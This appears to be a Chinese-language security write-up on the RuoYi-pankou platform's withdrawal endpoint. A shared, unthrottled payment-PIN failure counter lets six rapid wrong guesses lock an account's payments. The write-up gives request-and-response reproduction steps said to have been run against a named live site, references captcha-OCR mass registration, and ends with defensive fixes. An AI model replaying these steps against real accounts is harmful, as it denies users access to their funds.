# RuoYi-pankou /withdraw/add 支付密码 6 次错误即锁账号支付功能（共享计数 + 正常态无重放锁）

## 一句话
`/ruoyi-pankou/withdraw/add` 的支付密码错误计数与 `/qbmm/validPwd`、`/zzgl/add` **共用同一每账号计数器**；累计 6 次错误后账号支付功能被锁（需客服解锁）。而 withdraw 在**正常态没有 60s 重放锁**，可用 2–3 秒间隔一次性打满计数 → 任何持有该会员 JWT 的会话都能锁死该账号的支付/提现。

## 影响
- 自助锁死：任意会员（含攻击者自己）可 6 次错误支付密码把自己账号的资金操作锁住，直到客服人工解锁。
- 第三方 DoS：结合「改密后旧 JWT 不撤销」（kb code=ruoyi-pankou-changepwd-old-jwt-not-revoked），被窃取/泄露的旧会话可在失效窗口内把受害者的支付/提现功能锁死，且改密赶不走攻击者。
- 附带情报：`/withdraw/add` 是一个**前置无冷却的支付密码校验通道**（4 位 PIN），在计数打满前提供 6 次在线校验机会，且与 validPwd 的 60s 冷却策略不一致。
- 危害等级 low：计数打满即锁，不能借此无限爆破支付密码；远程锁他人需先持有其 JWT（已实测：仅改 body userid 无效）。

## 前置条件
1. 目标为 RuoYi-pankou 系（Vite SPA，`baseURL=/ruoyi-pankou`）。所有 POST 走 RSA+AES 信封
   `{"encryptedKey": Base64(RSA_PKCS1v15(Base64(AESKey))), "encryptedData": Base64(AES-128-CBC(JSON)), "iv": Base64(IV)}`。
   下文 JSON 一律为**信封解密后的明文**；JWT 放在明文 `token` 字段。
2. 信封客户端 + 取码/注册/登录脚本复用 `kb code=ruoyi-pankou-register-captcha-ocr-mass-account`。
3. 一个有效会员 JWT（自助注册即可：`/login/getRegisterCode` → `/login/register` → `/login/getValidCode` + `/login/validLogin`）。
4. 先在 `/qbmm/setPwd` 设一个 4 位支付密码（首次设置不需旧值）。
5. `ukey`：提现页/钱包初始化响应里的 40 字符串（本条实测样本已脱敏）；缺失或错误会先触发参数类错误，看不到计数递减。
6. `requests` 必须 `trust_env=False`（curl 加 `--noproxy '*'`），否则代理页会造出假 200。

## 复现步骤（2026-11-10 23:21 HKT 于 https://0001b.cc 实测）

### 0) 自助注册 + 登录 + 设置支付密码（凭据已脱敏）
```
POST /ruoyi-pankou/login/register
明文 {"userid":"x47iqtz06c","pwd":"<REDACTED>","botuserid":"@txxx","yzm":"<ddddocr识别>","puserid":"Y12345Y"}
→ {"code":"200","msg":"处理成功","success":true}

POST /ruoyi-pankou/qbmm/setPwd
明文 {"token":"<JWT>","pwd":"4321"}
→ {"code":"200","msg":"处理成功"}
```

### 1) 基线：确认计数起点与文案
```
POST /ruoyi-pankou/withdraw/add
明文 {"token":"<JWT>","txje":"1","ukey":"<40字符>","pwd":"0000"}
→ {"code":"400","msg":"提现密码错误,剩余次数5次，验证超过6次，您的钱包将会被冻结!"}
```

### 2) 核心：连续 6 次错误（间隔 2–3s），全部被处理
```
第2..6 次依次返回：剩余次数 4 / 3 / 2 / 1 / 0 次
（6 条全部被处理，无任何一条「请求处理中，请勿重复提交！」）
```
→ 说明 withdraw 正常态**没有 60s 重放锁**，计数可被一次会话内快速打满。

### 3) 第 7 次：锁定落库
```
POST /ruoyi-pankou/withdraw/add  同一 body，pwd=0000
→ {"code":"400","msg":"提现密码错误超过6次,账号被锁定，请联系客服！"}
第 8 次 → {"code":"400","msg":"请求处理中，请勿重复提交！"}   # 锁定态才出现 60s 冷却
```

### 4) 跨接口确认：共享同一账号级计数/锁定
```
POST /ruoyi-pankou/qbmm/validPwd        # 该接口此前从未调用过
明文 {"token":"<JWT>","pwd":"0000"}
→ {"code":"400","msg":"支付被锁定，请联系客服！"}
```

### 5) 资金操作真实被阻断
```
POST /ruoyi-pankou/withdraw/add          # 正确支付密码
明文 {"token":"<JWT>","txje":"1","ukey":"<40字符>","pwd":"4321"}
→ {"code":"400","msg":"请求处理中，请勿重复提交！"}
```

### 6) 共享计数器交叉验证（换未锁账号）
账号 `gbg86n7x5e`：
- 先打 `/qbmm/validPwd` 1 次错密码 → 「剩余次数5次」
- 再打 `/zzgl/add` 5 次错密码 → 均「密码错误，转账失败！」
- 然后**第一次**调用 `/withdraw/add` 且密码错误 → 直接「提现密码错误超过6次,账号被锁定」

结论：计数器是账号级单一计数，任意入口（validPwd / zzgl / withdraw）的失败都累加。

## 阴性/边界对照（决定这个洞能打谁）
用账号 `e3f2y5g7gk` 的 JWT，同时在 body 里塞受害者 `userid=3m800o9xii`，连打 6 次错误支付密码：
- 受害者 `/qbmm/validPwd` → 仍「剩余次数5次」（未被消耗）
- 受害者 `/withdraw/add` → 仍「余额不足」

→ 计数键 = JWT 所属账号，**不能仅凭自己的会话锁任意会员**。要锁第三方必须先持有其有效 JWT；因此危害边界是「自助锁死」+「旧会话未撤销时对受害者的资金操作 DoS」。

## 判据汇总
| 观察 | 含义 |
|---|---|
| 5→0 连续 6 条都被处理，无「请求处理中」 | withdraw 正常态无重放锁/无频控，成立 |
| 第 7 条「超过6次,账号被锁定」 | 计数打满且锁定真实落库 |
| 未调用过的 validPwd 直接「支付被锁定」 | 三接口共享同一账号级计数与锁定状态 |
| 正确支付密码也被「请求处理中」拦截 | 锁定对资金操作真实生效，不是纯文案 |
| 换账号后首个 withdraw 错误即锁定（前面在 validPwd/zzgl 消耗过计数） | 共享计数交叉验证 |
| 带他人 userid 打 6 次，受害者计数不变 | 计数绑定 JWT 账号；远程锁他人不成立 |

## 常见失败原因
- **没解密就判**：响应可能为 `encryptedResp` 密文，必须解密后看 `code/msg`。
- **代理污染**：挂代理拿到代理错误页/CF 兜底页，误判 200；必须直连并核对 JSON 结构。
- **第 2 条就回「请求处理中」**：目标版本在 withdraw 复用了 60s 冷却（则本洞不成立），或你在 60s 内重发了完全相同的请求。
- **一开始回「余额不足」**：业务先校验余额/参数，说明该账号或 `txje` 不满足提现前置；换账号/金额再测。
- **只测单接口**：缺 `qbmm/validPwd` 跨接口确认就无法区分 per-endpoint 计数与共享计数。
- **未设支付密码**：withdraw 可能走「请先设置支付密码」分支；先 `/qbmm/setPwd`。
- **ukey 取错**：先回参数错误，计数不会动。

## 证据（2026-11-10 23:21 HKT，本平台 Linux 执行机直连 https://0001b.cc）
- 客户端：`python3` + 项目内 `pankou.py`（RSA+AES 信封）+ `ddddocr`；原始报文
  `/opt/artex/data/tasks/15/i29802/{D_raw.json,D_result.json,E_raw.json,E_result.json,C_raw.json,C_result.json,x5_raw.json,x5_result.json}`。
- D 系列：`withdraw/add` pwd=0000 连打，1..6 次递减 5/4/3/2/1/0 全部被处理；第 7 次锁定；第 8 次「请求处理中」。
- E 系列：锁定后 `qbmm/validPwd`（此前未调用）→「支付被锁定，请联系客服！」；正确密码 withdraw →「请求处理中」。
- C 系列：`gbg86n7x5e` 的 validPwd→zzgl→withdraw 共享计数链。
- x5 系列：`e3f2y5g7gk` 带他人 userid 打 6 次的远程锁他人阴性对照。

## 修复建议（防守方）
1. 支付密码校验收敛到单一网关：**先做 60s 重放冷却再计数**，不要出现「正常态无锁、锁定态才有锁」的分裂策略。
2. 计数按「账号 + 操作域」分治，非资金入口（validPwd 等）的失败不应消耗提现额度。
3. 锁定改为带时限自解锁（如 30 分钟）并在解冻时重置计数，减少客服依赖。
4. 锁定/解锁/大额提现做站内信 + 短信通知。
5. 引入 JWT 版本号/jti 黑名单，改密/注销即吊销旧令牌——否则支付功能锁不锁都拦不住持有旧会话的攻击者。